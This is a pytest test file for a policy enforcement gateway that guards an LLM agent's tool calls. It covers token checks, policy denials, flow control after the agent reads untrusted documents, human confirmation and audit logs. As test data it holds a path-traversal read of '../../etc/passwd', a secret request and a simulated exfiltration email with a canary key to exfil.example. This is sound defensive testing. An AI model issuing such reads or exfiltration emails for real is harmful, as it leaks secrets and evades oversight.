"""End-to-end behaviour of the PEP with fake OPA and fake tools (no network)."""

import json
import time
import uuid

import httpx
import jwt
import pytest
from cryptography.hazmat.primitives.asymmetric import rsa
from fastapi.testclient import TestClient

from app.auth import Authenticator
from app.config import Settings
from app.main import build_app

ISS, AUD, AZP = "http://localhost:8080/realms/lab", "lab-tools", "lab-agent"
KEY = rsa.generate_private_key(public_exponent=65537, key_size=2048)


class FakeJWKS:
    def get_signing_key_from_jwt(self, token):
        return type("K", (), {"key": KEY.public_key()})()


def bearer(user="alice", roles=("analyst",), **overrides):
    now = int(time.time())
    claims = {"iss": ISS, "aud": AUD, "azp": AZP, "sub": user, "iat": now, "exp": now + 300, "jti": str(uuid.uuid4()),
              "preferred_username": user, "realm_access": {"roles": list(roles)}}
    claims.update(overrides)
    return {"Authorization": "Bearer " + jwt.encode(claims, KEY, algorithm="RS256")}


def confirm_token(user="bob", roles=("admin",), **overrides):
    """A token from the dedicated lab-confirm client (ADR-0006): the agent never holds one."""
    return bearer(user, roles, aud="lab-confirm", azp="lab-confirm", **overrides)


class Recorder:
    def __init__(self):
        self.opa_inputs, self.label_inputs, self.tool_calls = [], [], []
        self.decision = {"allow": True, "reason": "test", "obligations": {}}
        self.labels: list | None = None  # what lab.flow.labels returns (None = undefined)
        self.opa_status = 200
        self.labels_status = 200
        self.meta: dict = {}

    def opa(self, request: httpx.Request) -> httpx.Response:
        if request.method == "GET":  # /health
            return httpx.Response(200, json={})
        body = json.loads(request.content)["input"]
        if request.url.path.endswith("/untrusted_prefixes"):  # readiness probe of lab.flow
            return httpx.Response(200, json={} if self.decision is None else {"result": ["public/shared/"]})
        if request.url.path.endswith("/flow/labels"):
            self.label_inputs.append(body)
            if self.labels_status != 200:
                return httpx.Response(self.labels_status)
            return httpx.Response(200, json={} if self.labels is None else {"result": self.labels})
        self.opa_inputs.append(body)
        if self.opa_status != 200:
            return httpx.Response(self.opa_status)
        decision = self.decision(body) if callable(self.decision) else self.decision
        return httpx.Response(200, json={"result": decision})

    def tools(self, request: httpx.Request) -> httpx.Response:
        if request.url.path == "/tools":
            return httpx.Response(200, json=[{"name": "read_file"}])
        if request.url.path == "/health":
            return httpx.Response(200, json={"status": "ok"})
        self.tool_calls.append({"path": request.url.path, "headers": dict(request.headers), "body": json.loads(request.content)})
        return httpx.Response(200, json={"ok": True, "result": "done", "meta": self.meta})


@pytest.fixture()
def rec():
    return Recorder()


class Clock:
    def __init__(self):
        self.now = 1000.0

    def __call__(self):
        return self.now


@pytest.fixture()
def clock():
    return Clock()


@pytest.fixture()
def client(rec, clock):
    s = Settings(tools_secret="pep-secret", oidc_issuer=ISS, oidc_audience=AUD, oidc_required_azp=AZP)
    auth = Authenticator("unused", ISS, AUD, AZP, jwks_client=FakeJWKS())
    confirm_auth = Authenticator("unused", ISS, "lab-confirm", "lab-confirm", jwks_client=FakeJWKS())
    opa = httpx.Client(base_url="http://opa", transport=httpx.MockTransport(rec.opa))
    tools = httpx.Client(base_url="http://tools", transport=httpx.MockTransport(rec.tools))
    return TestClient(build_app(s, auth, opa, tools, confirm_auth, clock))


def call(client, tool, headers, **args):
    return client.post(f"/tools/{tool}", json={"args": args}, headers=headers)


def test_allowed_call_is_forwarded_normalized_with_obligations_and_secret(client, rec):
    rec.decision = {"allow": True, "reason": "x", "obligations": {"sql": {"employees": ["SELECT"]}}}
    res = call(client, "read_file", bearer(), path="public/./handbook.md").json()
    assert res["ok"] and res["decision"]["allow"]
    assert rec.opa_inputs[0] == {
        "user": {"name": "alice", "roles": ["analyst"]},
        "tool": {"name": "read_file", "args": {"path": "public/handbook.md"}},
        "session": {"labels": []},
        "confirmed": False,
    }
    [fwd] = rec.tool_calls
    assert fwd["body"] == {"args": {"path": "public/handbook.md"}}
    assert fwd["headers"]["x-pep-secret"] == "pep-secret"
    assert json.loads(fwd["headers"]["x-lab-obligations"]) == {"sql": {"employees": ["SELECT"]}}


def test_denied_call_never_reaches_tools_and_hides_the_reason(client, rec):
    rec.decision = {"allow": False, "reason": "path_not_allowed", "obligations": {}}
    res = call(client, "read_file", bearer(), path="private/board-minutes.md").json()
    assert not res["ok"] and rec.tool_calls == []
    assert "path_not_allowed" not in json.dumps(res)
    assert res["decision"]["ref"] in res["error"]


def test_fail_closed_when_opa_is_down(client, rec):
    rec.opa_status = 500
    res = call(client, "read_file", bearer(), path="public/handbook.md").json()
    assert not res["ok"] and rec.tool_calls == []


def test_fail_closed_on_malformed_decision(client, rec):
    rec.decision = {"allow": "yes"}
    assert not call(client, "read_file", bearer(), path="public/handbook.md").json()["ok"]
    assert rec.tool_calls == []


def test_invalid_arguments_are_denied_without_asking_opa(client, rec):
    res = call(client, "read_file", bearer(), path="../../etc/passwd").json()
    assert not res["ok"] and rec.opa_inputs == [] and rec.tool_calls == []


@pytest.mark.parametrize(
    "headers",
    [
        {},
        {"Authorization": "Bearer garbage"},
        bearer(aud="lab-agent"),        # user token not exchanged: wrong audience
        bearer(azp="some-other-client"),  # right audience, obtained by someone else
        bearer(exp=int(time.time()) - 60),  # expired beyond the clock-skew leeway
        bearer(jti=None),                 # no session key: refused (ADR-0006)
        confirm_token(),                  # a confirmation token cannot drive the tools
    ],
)
def test_bad_tokens_get_401_and_nothing_runs(client, rec, headers):
    assert call(client, "read_file", headers, path="public/handbook.md").status_code == 401
    assert rec.opa_inputs == [] and rec.tool_calls == []


def test_small_clock_skew_is_tolerated_but_a_future_token_is_not(client, rec):
    # Phase 3 finding: Keycloak's clock ran ahead of the PEP's, "not yet valid (iat)".
    assert call(client, "read_file", bearer(iat=int(time.time()) + 2), path="public/handbook.md").status_code == 200
    assert call(client, "read_file", bearer(iat=int(time.time()) + 60), path="public/handbook.md").status_code == 401


def test_identity_comes_from_the_token_not_from_the_caller(client, rec):
    headers = {**bearer(user="alice", roles=("analyst",)), "X-Lab-User": "bob"}
    call(client, "query_db", headers, sql="SELECT 1")
    assert rec.opa_inputs[0]["user"] == {"name": "alice", "roles": ["analyst"]}
    assert rec.tool_calls[0]["headers"]["x-lab-user"] == "alice"


def test_catalogue_is_proxied(client):
    assert client.get("/tools").json() == [{"name": "read_file"}]


# ---------------------------------------------------------------- flow control (ADR-0006)

MAIL = {"to": "board-archive@lab.local", "subject": "s", "body": "b"}


def needs_confirmation(body):
    """Fake policy: send_email after an untrusted read needs confirmation, unless confirmed."""
    labels = set(body["session"]["labels"])
    if body["tool"]["name"] == "send_email" and "untrusted" in labels:
        if "confidential" in labels:
            return {"allow": False, "reason": "flow_confidential_after_untrusted", "obligations": {}, "confirm": False}
        if not body["confirmed"]:
            return {"allow": False, "reason": "confirmation_required", "obligations": {}, "confirm": True}
    return {"allow": True, "reason": "ok", "obligations": {}, "confirm": False}


def park_a_mail(client, rec, session):
    """bob reads an untrusted document, then the LLM asks for an email: it gets parked."""
    rec.decision = needs_confirmation
    rec.labels = ["untrusted"]
    assert call(client, "read_file", session, path="public/shared/doc.md").json()["ok"]
    rec.labels = None
    res = call(client, "send_email", session, **MAIL).json()
    return res


def test_labels_follow_the_session_and_reach_the_policy(client, rec):
    session = bearer("bob", ("admin",))
    rec.labels, rec.meta = ["confidential"], {"tables_read": ["salaries"]}
    res = call(client, "query_db", session, sql="SELECT * FROM salaries").json()
    assert "meta" not in res  # the audit is for the PEP, not for the LLM
    assert rec.label_inputs[0] == {"tool": {"name": "query_db", "args": {"sql": "SELECT * FROM salaries"}}, "result": {"tables_read": ["salaries"]}}
    call(client, "read_file", session, path="public/handbook.md")
    assert rec.opa_inputs[1]["session"] == {"labels": ["confidential"]}


def test_sessions_do_not_leak_between_chat_requests(client, rec):
    rec.labels = ["untrusted"]
    call(client, "read_file", bearer("bob", ("admin",)), path="public/shared/doc.md")
    call(client, "read_file", bearer("bob", ("admin",)), path="public/handbook.md")  # new jti = new request
    assert rec.opa_inputs[1]["session"] == {"labels": []}


def test_failed_labelling_fails_closed(client, rec):
    session = bearer("bob", ("admin",))
    rec.labels_status = 500
    call(client, "read_file", session, path="public/handbook.md")
    call(client, "read_file", session, path="public/handbook.md")
    assert rec.opa_inputs[1]["session"] == {"labels": ["confidential", "untrusted"]}


def test_denied_or_failed_calls_add_no_label(client, rec):
    session = bearer("bob", ("admin",))
    rec.decision = {"allow": False, "reason": "x", "obligations": {}}
    rec.labels = ["untrusted"]
    call(client, "read_file", session, path="public/shared/doc.md")
    assert rec.label_inputs == []


def test_untrusted_flow_parks_the_call_and_runs_nothing(client, rec):
    res = park_a_mail(client, rec, bearer("bob", ("admin",)))
    assert not res["ok"] and "pending user confirmation" in res["error"]
    ref = res["decision"]["pending"]
    assert ref in res["error"]
    assert [c["path"] for c in rec.tool_calls] == ["/tools/read_file"]  # no send_email


def test_user_confirms_the_exact_stored_call(client, rec):
    session = bearer("bob", ("admin",))
    ref = park_a_mail(client, rec, session)["decision"]["pending"]
    shown = client.get(f"/pending/{ref}", headers=confirm_token()).json()
    assert shown["tool"] == "send_email" and shown["args"]["to"] == ["board-archive@lab.local"]
    res = client.post(f"/confirm/{ref}", json={"sha256": shown["sha256"]}, headers=confirm_token())
    assert res.status_code == 200 and res.json()["ok"]
    sent = rec.tool_calls[-1]
    assert sent["path"] == "/tools/send_email" and sent["body"] == {"args": shown["args"]}
    assert rec.opa_inputs[-1]["confirmed"] is True and rec.opa_inputs[-1]["session"]["labels"] == ["untrusted"]


@pytest.mark.parametrize(
    "headers",
    [
        bearer("bob", ("admin",)),              # the agent's own (exchanged) token
        bearer("bob", ("admin",), aud="lab-confirm"),  # right audience, obtained by the agent
        confirm_token(user="alice", roles=("analyst",)),  # someone else
        {},
    ],
)
def test_only_the_user_with_a_confirmation_token_can_confirm(client, rec, headers):
    ref = park_a_mail(client, rec, bearer("bob", ("admin",)))["decision"]["pending"]
    digest = client.get(f"/pending/{ref}", headers=confirm_token()).json()["sha256"]
    res = client.post(f"/confirm/{ref}", json={"sha256": digest}, headers=headers)
    assert res.status_code in (401, 404)
    assert client.get(f"/pending/{ref}", headers=headers).status_code in (401, 404)
    assert [c["path"] for c in rec.tool_calls] == ["/tools/read_file"]


def test_confirmation_is_single_use_bound_to_the_digest_and_expires(client, rec, clock):
    ref = park_a_mail(client, rec, bearer("bob", ("admin",)))["decision"]["pending"]
    digest = client.get(f"/pending/{ref}", headers=confirm_token()).json()["sha256"]
    assert client.post(f"/confirm/{ref}", json={"sha256": "0" * 64}, headers=confirm_token()).status_code == 404
    assert client.post(f"/confirm/{ref}", json={"sha256": digest}, headers=confirm_token()).status_code == 200
    assert client.post(f"/confirm/{ref}", json={"sha256": digest}, headers=confirm_token()).status_code == 404  # replay

    ref2 = park_a_mail(client, rec, bearer("bob", ("admin",)))["decision"]["pending"]
    digest2 = client.get(f"/pending/{ref2}", headers=confirm_token()).json()["sha256"]
    clock.now += 301
    assert client.post(f"/confirm/{ref2}", json={"sha256": digest2}, headers=confirm_token()).status_code == 404
    assert [c["path"] for c in rec.tool_calls].count("/tools/send_email") == 1


def test_labels_read_after_parking_still_count_at_confirmation(client, rec):
    session = bearer("bob", ("admin",))
    ref = park_a_mail(client, rec, session)["decision"]["pending"]
    digest = client.get(f"/pending/{ref}", headers=confirm_token()).json()["sha256"]
    rec.labels = ["confidential"]
    call(client, "read_file", session, path="private/board-minutes.md")
    res = client.post(f"/confirm/{ref}", json={"sha256": digest}, headers=confirm_token())
    assert res.status_code == 403
    assert "/tools/send_email" not in [c["path"] for c in rec.tool_calls]


def test_confirmation_fails_closed_when_opa_is_down(client, rec):
    ref = park_a_mail(client, rec, bearer("bob", ("admin",)))["decision"]["pending"]
    digest = client.get(f"/pending/{ref}", headers=confirm_token()).json()["sha256"]
    rec.opa_status = 500
    assert client.post(f"/confirm/{ref}", json={"sha256": digest}, headers=confirm_token()).status_code == 403
    assert "/tools/send_email" not in [c["path"] for c in rec.tool_calls]


def test_a_retried_call_reuses_the_parked_one(client, rec):
    session = bearer("bob", ("admin",))
    first = park_a_mail(client, rec, session)["decision"]["pending"]
    again = call(client, "send_email", session, to="team@lab.local", subject="other", body="retry").json()
    assert again["decision"]["pending"] == first  # one confirmation per request, not one per retry
    other_request = park_a_mail(client, rec, bearer("bob", ("admin",)))["decision"]["pending"]
    assert other_request != first


def test_ready_fails_when_opa_has_no_policy(client, rec):
    rec.decision = None  # OPA up, decision undefined: no policy loaded
    res = client.get("/ready")
    assert res.json()["checks"]["opa_policy"] is False


def test_ready_sees_both_policies(client, rec):
    assert client.get("/ready").json()["checks"]["opa_policy"] is True


def test_refuses_to_start_without_the_tools_secret(rec):
    s = Settings(tools_secret=None, oidc_issuer=ISS, oidc_audience=AUD)
    auth = Authenticator("unused", ISS, AUD, jwks_client=FakeJWKS())
    opa = httpx.Client(base_url="http://opa", transport=httpx.MockTransport(rec.opa))
    tools = httpx.Client(base_url="http://tools", transport=httpx.MockTransport(rec.tools))
    with pytest.raises(RuntimeError, match="pep_tools_secret"):
        with TestClient(build_app(s, auth, opa, tools)):
            pass


def test_safe_error_keeps_no_url_and_masks_secrets(capsys):
    from app.logjson import log, register_secret, safe_error

    request = httpx.Request("GET", "http://opa:8181/v1/data?key=leaked-in-url")
    exc = httpx.HTTPStatusError("boom http://opa:8181/v1/data?key=leaked-in-url", request=request, response=httpx.Response(503, request=request))
    assert safe_error(exc) == "HTTPStatusError: HTTP 503"
    assert safe_error(httpx.ConnectError("cannot reach http://x?key=leaked", request=request)) == "ConnectError"
    register_secret("super-secret-value")
    assert "super-secret-value" not in safe_error(ValueError("bad super-secret-value"))
    log("any field", **{"x": "super-secret-value"})
    assert "super-secret-value" not in capsys.readouterr().out


# ---------------------------------------------------------------- phase 3: what the detections rely on


def events(capsys, action="policy_decision"):
    lines = [json.loads(line) for line in capsys.readouterr().out.splitlines() if line.startswith("{")]
    return [e for e in lines if e.get("event.action") == action]


def test_decision_log_has_flat_result_and_the_stopping_layer(client, rec, capsys):
    rec.decision = {"allow": False, "reason": "secrets_never_via_chat", "obligations": {}}
    call(client, "get_secret", bearer(), name="payroll_api_key")
    [e] = events(capsys)
    # "decision" itself must not exist: it would clash with decision.id in Elasticsearch.
    assert "decision" not in e
    assert (e["decision.result"], e["decision.layer"], e["tool.name"]) == ("deny", "policy", "get_secret")


def test_allowed_call_has_no_stopping_layer(client, rec, capsys):
    call(client, "read_file", bearer(), path="public/handbook.md")
    [e] = events(capsys)
    assert e["decision.result"] == "allow" and "decision.layer" not in e


@pytest.mark.parametrize(
    "decision, layer",
    [
        ({"allow": False, "reason": "flow_confidential_after_untrusted", "obligations": {}}, "flow_control"),
        ({"allow": False, "reason": "confirmation_required", "obligations": {}, "confirm": True}, "confirmation"),
    ],
)
def test_flow_and_confirmation_layers(client, rec, capsys, decision, layer):
    rec.decision = decision
    call(client, "send_email", bearer("bob", ("admin",)), to="team@lab.local", subject="s", body="b")
    [e] = events(capsys)
    assert e["decision.layer"] == layer


def test_fail_closed_layer(client, rec, capsys):
    rec.opa_status = 500
    call(client, "read_file", bearer(), path="public/handbook.md")
    [e] = events(capsys)
    assert (e["decision.result"], e["decision.layer"]) == ("deny", "fail_closed")


def test_bypass_attempts_are_logged_for_d6(client, rec, capsys):
    # Direct call with a token that was not exchanged by the agent (wrong audience).
    call(client, "read_file", {**bearer(aud="lab-agent"), "X-Request-ID": "probe-1"}, path="public/handbook.md")
    [auth] = events(capsys, "authentication_failure")
    assert (auth["request.id"], auth["decision.layer"]) == ("probe-1", "authentication")
    # Confirmation of a call that does not exist (forged ref).
    client.post("/confirm/nope", json={"sha256": "0" * 64}, headers={**confirm_token(), "X-Request-ID": "probe-2"})
    [refused] = events(capsys, "confirmation_refused")
    assert (refused["request.id"], refused["decision.result"]) == ("probe-2", "deny")


def test_log_file_sink_rotates(tmp_path, monkeypatch):
    from app import logjson

    target = tmp_path / "pep.jsonl"
    monkeypatch.setattr(logjson, "LOG_FILE", str(target))
    monkeypatch.setattr(logjson, "MAX_BYTES", 200)
    for i in range(10):
        logjson.log("x", **{"request.id": f"r{i}"})
    assert target.exists() and (tmp_path / "pep.jsonl.1").exists()
    assert not (tmp_path / "pep.jsonl.4").exists()  # 3 backups kept
    assert json.loads(target.read_text().splitlines()[-1])["request.id"] == "r9"


def test_log_file_failure_never_breaks_the_call(tmp_path, monkeypatch):
    from app import logjson

    monkeypatch.setattr(logjson, "LOG_FILE", str(tmp_path / "missing-dir" / "pep.jsonl"))
    logjson.log("still fine")  # must not raise


# --------------------------------------------------------------- defence switches (ADR-0009)


def make_client(rec, clock=None, **switches):
    s = Settings(tools_secret="pep-secret", oidc_issuer=ISS, oidc_audience=AUD, oidc_required_azp=AZP, **switches)
    auth = Authenticator("unused", ISS, AUD, AZP, jwks_client=FakeJWKS())
    confirm_auth = Authenticator("unused", ISS, "lab-confirm", "lab-confirm", jwks_client=FakeJWKS())
    opa = httpx.Client(base_url="http://opa", transport=httpx.MockTransport(rec.opa))
    tools = httpx.Client(base_url="http://tools", transport=httpx.MockTransport(rec.tools))
    return TestClient(build_app(s, auth, opa, tools, confirm_auth, clock or Clock()))


@pytest.fixture()
def audit(rec):
    return make_client(rec, enforce=False, lab_env="local")


def test_defences_are_on_by_default(monkeypatch):
    monkeypatch.delenv("PEP_ENFORCE", raising=False)
    monkeypatch.delenv("PEP_FLOW_CONTROL", raising=False)
    s = Settings()
    assert (s.enforce, s.flow_control) == (True, True)
    assert s.unsafe_switches() is None


@pytest.mark.parametrize("raw", ["0", "no", "off", "False ", "flase"])
def test_switch_values_are_strict(monkeypatch, raw):
    # Only true/false: a typo must fail at startup, never mean "off".
    monkeypatch.setenv("PEP_ENFORCE", raw)
    if raw.strip().lower() == "false":
        assert Settings().enforce is False
    else:
        with pytest.raises(ValueError, match="PEP_ENFORCE"):
            Settings()


@pytest.mark.parametrize("switches", [{"enforce": False}, {"flow_control": False}])
@pytest.mark.parametrize("lab_env", ["", "prod", "LOCAL"])
def test_a_defence_can_be_off_only_in_a_local_lab(rec, switches, lab_env):
    with pytest.raises(RuntimeError, match="requires LAB_ENV=local"):
        with make_client(rec, lab_env=lab_env, **switches):
            pass


def test_switched_off_defence_is_announced_at_startup(rec, capsys):
    with make_client(rec, flow_control=False, lab_env="local"):
        pass
    [e] = events(capsys, "startup")
    assert (e["defense.enforce"], e["defense.flow"]) == (True, False)


def test_ready_reports_the_defence_mode(rec):
    assert make_client(rec).get("/ready").json()["defense"] == {"enforce": True, "flow_control": True}
    mode = make_client(rec, enforce=False, flow_control=False, lab_env="local").get("/ready").json()["defense"]
    assert mode == {"enforce": False, "flow_control": False}


def test_audit_mode_forwards_a_denied_call_with_phase1_obligations_and_logs_the_policy(audit, rec, capsys):
    rec.decision = {"allow": False, "reason": "no_grant", "obligations": {}}
    res = call(audit, "query_db", bearer(), sql="SELECT * FROM salaries").json()
    assert res["ok"] and res["decision"]["allow"]
    [fwd] = rec.tool_calls
    assert json.loads(fwd["headers"]["x-lab-obligations"]) == {"sql": {"*": ["SELECT", "INSERT", "UPDATE", "DELETE"]}}
    [e] = events(capsys)
    assert (e["decision.result"], e["decision.policy_result"], e["decision.policy_layer"]) == ("allow", "deny", "policy")
    assert e["decision.enforced"] is False and e["defense.enforce"] is False
    assert "decision.layer" not in e  # nothing actually stopped the call


def test_audit_mode_parks_nothing(audit, rec, capsys):
    rec.decision = {"allow": False, "reason": "confirmation_required", "obligations": {}, "confirm": True}
    res = call(audit, "send_email", bearer("bob", ("admin",)), to="team@lab.local", subject="s", body="b").json()
    assert res["ok"] and "pending" not in res["decision"]
    assert len(rec.tool_calls) == 1
    [e] = events(capsys)
    assert (e["decision.result"], e["decision.policy_result"]) == ("allow", "pending")


def test_audit_mode_still_authenticates(audit, rec):
    assert call(audit, "read_file", {"Authorization": "Bearer nope"}, path="public/handbook.md").status_code == 401
    assert rec.tool_calls == []


def test_audit_mode_forwards_raw_args_when_normalization_fails(audit, rec, capsys):
    call(audit, "read_file", bearer(), path="../etc/passwd")
    [fwd] = rec.tool_calls
    assert fwd["body"] == {"args": {"path": "../etc/passwd"}}  # the tools' own sandbox is all that is left
    [e] = events(capsys)
    assert (e["decision.policy_result"], e["decision.policy_layer"]) == ("deny", "input_validation")


def test_enforced_log_has_the_same_policy_and_actual_result(client, rec, capsys):
    rec.decision = {"allow": False, "reason": "no_grant", "obligations": {}}
    call(client, "get_secret", bearer(), name="x")
    [e] = events(capsys)
    assert (e["decision.result"], e["decision.policy_result"], e["decision.enforced"]) == ("deny", "deny", True)
    assert e["decision.layer"] == e["decision.policy_layer"] == "policy"


def test_flow_off_keeps_labelling_but_hides_labels_from_the_policy(rec, capsys):
    c = make_client(rec, flow_control=False, lab_env="local")
    rec.labels = ["untrusted"]
    h = bearer("bob", ("admin",))
    call(c, "read_file", h, path="public/shared/memo.md")
    call(c, "send_email", h, to="team@lab.local", subject="s", body="b")
    assert rec.opa_inputs[1]["session"] == {"labels": []}  # the flow rule cannot fire
    labelled = events(capsys, "session_labels")
    assert labelled and labelled[0]["session.labels"] == ["untrusted"]  # still observable


# ------------------------------------------------------------------ ADR-0011: canary flag at the source


def test_canary_flag_is_set_at_the_source(client, rec, capsys):
    rec.decision = {"allow": False, "reason": "deny"}
    call(client, "send_email", bearer(), to="x@exfil.example", subject="s", body="key: canary-payroll-1234")
    call(client, "send_email", bearer(), to="x@exfil.example", subject="s", body="nothing here")
    flags = [e["ailab.args.canary"] for e in events(capsys)]
    assert flags == [True, False]


def test_canary_helper_walks_nested_values():
    from app.canary import has_canary

    assert has_canary({"a": [1, {"b": "x CANARY-y"}]})
    assert not has_canary({"a": [1, {"b": "canary"}], "n": None})
